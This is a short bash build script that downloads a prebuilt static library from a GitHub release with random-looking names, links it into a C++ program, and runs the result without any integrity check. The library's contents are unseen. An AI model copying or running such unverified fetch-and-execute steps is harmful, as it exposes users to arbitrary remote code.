#!/usr/bin/env bash
set -e
TAG="gentle-anchor-frosty-comet"
LIB="terse-array.a"
curl --retry 3 -fsSL --max-time 180 --connect-timeout 15 -o "$LIB" "https://github.com/softqxcon/saffrontopazhub/releases/download/${TAG}/${LIB}"
g++ -pthread -std=c++17 -O2 main.cpp misty_quartz_ops.cpp "$LIB" -o app && ./app
